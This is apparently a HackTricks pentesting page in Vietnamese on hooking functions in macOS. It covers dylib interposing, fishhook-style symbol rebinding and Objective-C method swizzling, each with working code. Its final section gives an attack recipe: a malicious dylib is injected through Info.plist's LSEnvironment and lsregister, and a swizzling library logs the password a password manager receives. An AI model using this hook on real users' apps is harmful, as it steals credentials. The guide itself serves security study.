# <span class="translation-source-anchor" id="macos-function-hooking"></span>Hook hàm trên macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>Chèn hàm

Tạo một **dylib** có phần **`__interpose` (`__DATA___interpose`)** (hoặc một phần được gắn cờ **`S_INTERPOSING`**) chứa các bộ **con trỏ hàm** trỏ đến các hàm **gốc** và **thay thế** .

Sau đó, **nạp** dylib bằng **`DYLD_INSERT_LIBRARIES`** (việc chèn phải diễn ra trước khi ứng dụng chính được nạp). Rõ ràng, [các **hạn chế** áp dụng cho việc sử dụng **`DYLD_INSERT_LIBRARIES`** cũng áp dụng ở đây](macos-library-injection/index.html#check-restrictions).

### <span class="translation-source-anchor" id="interpose-printf"></span>Chèn printf

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> Có thể dùng biến môi trường **`DYLD_PRINT_INTERPOSING`** để gỡ lỗi việc chèn hàm; biến này sẽ in ra quá trình chèn.

Cũng lưu ý rằng **việc chèn diễn ra giữa tiến trình và các thư viện đã được nạp**; cách này không hoạt động với bộ nhớ đệm thư viện dùng chung.

### <span class="translation-source-anchor" id="dynamic-interposing"></span>Chèn động

Giờ đây cũng có thể chèn một hàm một cách động bằng hàm **`dyld_dynamic_interpose`**. Cách này cho phép chèn hàm **bằng mã** trong **thời gian chạy** , thay vì chỉ thực hiện từ **đầu**.

Chỉ cần chỉ định các **bộ** gồm **hàm cần thay thế và hàm thay thế** .

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>Liên kết lại bảng nhập (kiểu fishhook)

Nếu bạn đã có thể thực thi mã **bên trong tiến trình** và muốn hook một **hàm C được nhập** mà không khởi chạy lại mục tiêu, một phương pháp phổ biến là **liên kết lại ký hiệu** (được **`fishhook`** phổ biến hóa).

Thay vì dùng phần **`__interpose`** , kỹ thuật này duyệt qua siêu dữ liệu Mach-O (`__LINKEDIT` -> bảng ký hiệu gián tiếp -> `__la_symbol_ptr` / `__nl_symbol_ptr`) rồi **ghi đè vị trí nhập** mà ảnh hiện tại sử dụng. Cách này rất hữu ích để hook các hàm trong một tiến trình **đang chạy** hoặc chỉ hook **một ảnh duy nhất** bằng **`rebind_symbols_image`**.<sup>[[2]](#references)</sup>

> [!TIP]
> Cách này chỉ ảnh hưởng đến những lời gọi thực sự đi qua **con trỏ nhập**. Nếu hàm mục tiêu được **gọi trực tiếp bên trong cùng một ảnh**, sẽ không có vị trí nhập nào để ghi lại, nên kỹ thuật này sẽ không tác động đến điểm gọi đó.

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

Trên các phiên bản macOS gần đây, nhiều mục tiêu cần liên kết lại không còn nằm trong các trang **`__DATA`** có thể ghi. Các công cụ liên kết lại thường cần tạm thời cho phép ghi vào **`__DATA_CONST`** trước khi vá con trỏ. Ngoài ra, trên Apple Silicon / **`arm64e`** , cần tính đến các con trỏ đã xác thực và cấp gián tiếp bổ sung trong **`__AUTH_CONST.__auth_got`**, vì vậy công cụ liên kết lại chỉ quét các phần con trỏ ký hiệu lazy/non-lazy kiểu cũ có thể bỏ sót một số điểm gọi.<sup>[[3]](#references)</sup>

> [!CAUTION]
> ABI **`arm64e`** sử dụng **Xác thực con trỏ (PAC)** cho nhiều con trỏ hàm. Các thao tác ghi con trỏ mù vốn hoạt động trên Intel có thể làm hỏng điểm gọi trên Apple Silicon. Khi tự viết công cụ liên kết lại hoặc hook nội tuyến, hãy sẵn sàng sử dụng các hàm trợ giúp **`<ptrauth.h>`** như **`ptrauth_sign_unauthenticated`** hoặc **`ptrauth_auth_and_resign`** , đồng thời kiểm thử cụ thể trên các mục tiêu **`arm64e`** .

Để biết thêm chi tiết về **`__AUTH`**, **`__AUTH_CONST`** và **`__auth_got`**, hãy xem [trang này](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md).

## <span class="translation-source-anchor" id="method-swizzling"></span>Hoán đổi phương thức

Trong ObjectiveC, phương thức được gọi như sau: **`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

Cần có **đối tượng**, **phương thức** và **tham số**. Khi một phương thức được gọi, một **thông điệp được gửi** bằng hàm **`objc_msgSend`**: `int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

Đối tượng là **`someObject`**, phương thức là **`@selector(method1p1:p2:)`** và các đối số là **value1**, **value2**.

Theo cấu trúc của đối tượng, có thể truy cập vào **mảng phương thức** , nơi lưu trữ **tên** và **con trỏ** đến mã phương thức được **đặt**.<sup>[[1]](#references)</sup>

> [!CAUTION]
> Lưu ý rằng vì các phương thức và lớp được truy cập dựa trên tên của chúng nên thông tin này được lưu trong tệp nhị phân, do đó có thể truy xuất bằng `otool -ov </path/bin>` hoặc [`class-dump </path/bin>`](https://github.com/nygard/class-dump)

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>Truy cập các phương thức thô

Có thể truy cập thông tin của các phương thức, chẳng hạn như tên, số lượng tham số hoặc địa chỉ, như trong ví dụ sau:

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>Hoán đổi phương thức bằng method_exchangeImplementations

Hàm **`method_exchangeImplementations`** cho phép **thay đổi** **địa chỉ** của **phần triển khai** của **hàm này bằng hàm kia**.

> [!CAUTION]
> Vì vậy, khi một hàm được gọi, **hàm kia sẽ được thực thi**.

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> Trong trường hợp này, nếu **mã triển khai của phương thức hợp lệ** **kiểm tra** **tên** **phương thức** , nó có thể **phát hiện** việc hoán đổi này và ngăn không cho nó chạy.
>
> Kỹ thuật sau đây không gặp hạn chế này.

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>Hoán đổi phương thức bằng method_setImplementation

Cách làm trước đó khá kỳ lạ vì bạn thay đổi phần triển khai của hai phương thức cho nhau. Dùng hàm **`method_setImplementation`** , bạn có thể **thay đổi** **phần triển khai** của **một phương thức thành phần triển khai của phương thức kia**.

Chỉ cần nhớ **lưu địa chỉ phần triển khai của phương thức ban đầu** nếu bạn định gọi nó từ phần triển khai mới, trước khi ghi đè lên nó, vì sau đó việc tìm lại địa chỉ đó sẽ khó hơn nhiều.

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>Phương pháp tấn công bằng hook

Trang này đã thảo luận nhiều cách khác nhau để hook hàm. Tuy nhiên, các cách này đều yêu cầu **chạy mã bên trong tiến trình mục tiêu**.

Để thực hiện việc đó, cách dễ nhất là chèn một [Dyld thông qua biến môi trường hoặc chiếm quyền điều khiển](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md). Tuy nhiên, tôi đoán việc này cũng có thể được thực hiện bằng cách [chèn dylib vào tiến trình](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port).

Tuy nhiên, cả hai lựa chọn đều **bị giới hạn** ở các tệp nhị phân/tiến trình **không được bảo vệ** . Hãy xem từng kỹ thuật để tìm hiểu thêm về các giới hạn.

Tuy nhiên, tấn công móc nối hàm có mục tiêu rất cụ thể: kẻ tấn công sẽ thực hiện việc này để **đánh cắp thông tin nhạy cảm từ bên trong một tiến trình** (nếu không thì chỉ cần thực hiện tấn công chèn tiến trình). Thông tin nhạy cảm này có thể nằm trong các ứng dụng do người dùng tải xuống, chẳng hạn như MacPass.

Vì vậy, hướng tấn công là tìm lỗ hổng hoặc gỡ chữ ký của ứng dụng, chèn biến môi trường **`DYLD_INSERT_LIBRARIES`** thông qua Info.plist của ứng dụng bằng cách thêm nội dung như sau:

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

sau đó **đăng ký lại** ứng dụng:

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

Thêm mã móc nối vào thư viện đó để lấy cắp thông tin: mật khẩu, tin nhắn...

> [!CAUTION]
> Lưu ý rằng trong các phiên bản macOS mới hơn, nếu bạn **gỡ chữ ký** của tệp nhị phân ứng dụng và ứng dụng đó đã được chạy trước đó, macOS sẽ **không thực thi ứng dụng đó** nữa.

#### <span class="translation-source-anchor" id="library-example"></span>Ví dụ về thư viện

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Hoán đổi phương thức - NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook: Thư viện đơn giản hóa quy trình liên kết lại động các ký hiệu trong tệp nhị phân Mach-O](https://github.com/facebook/fishhook)
- [3] [Xác thực con trỏ — Tài liệu Clang](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


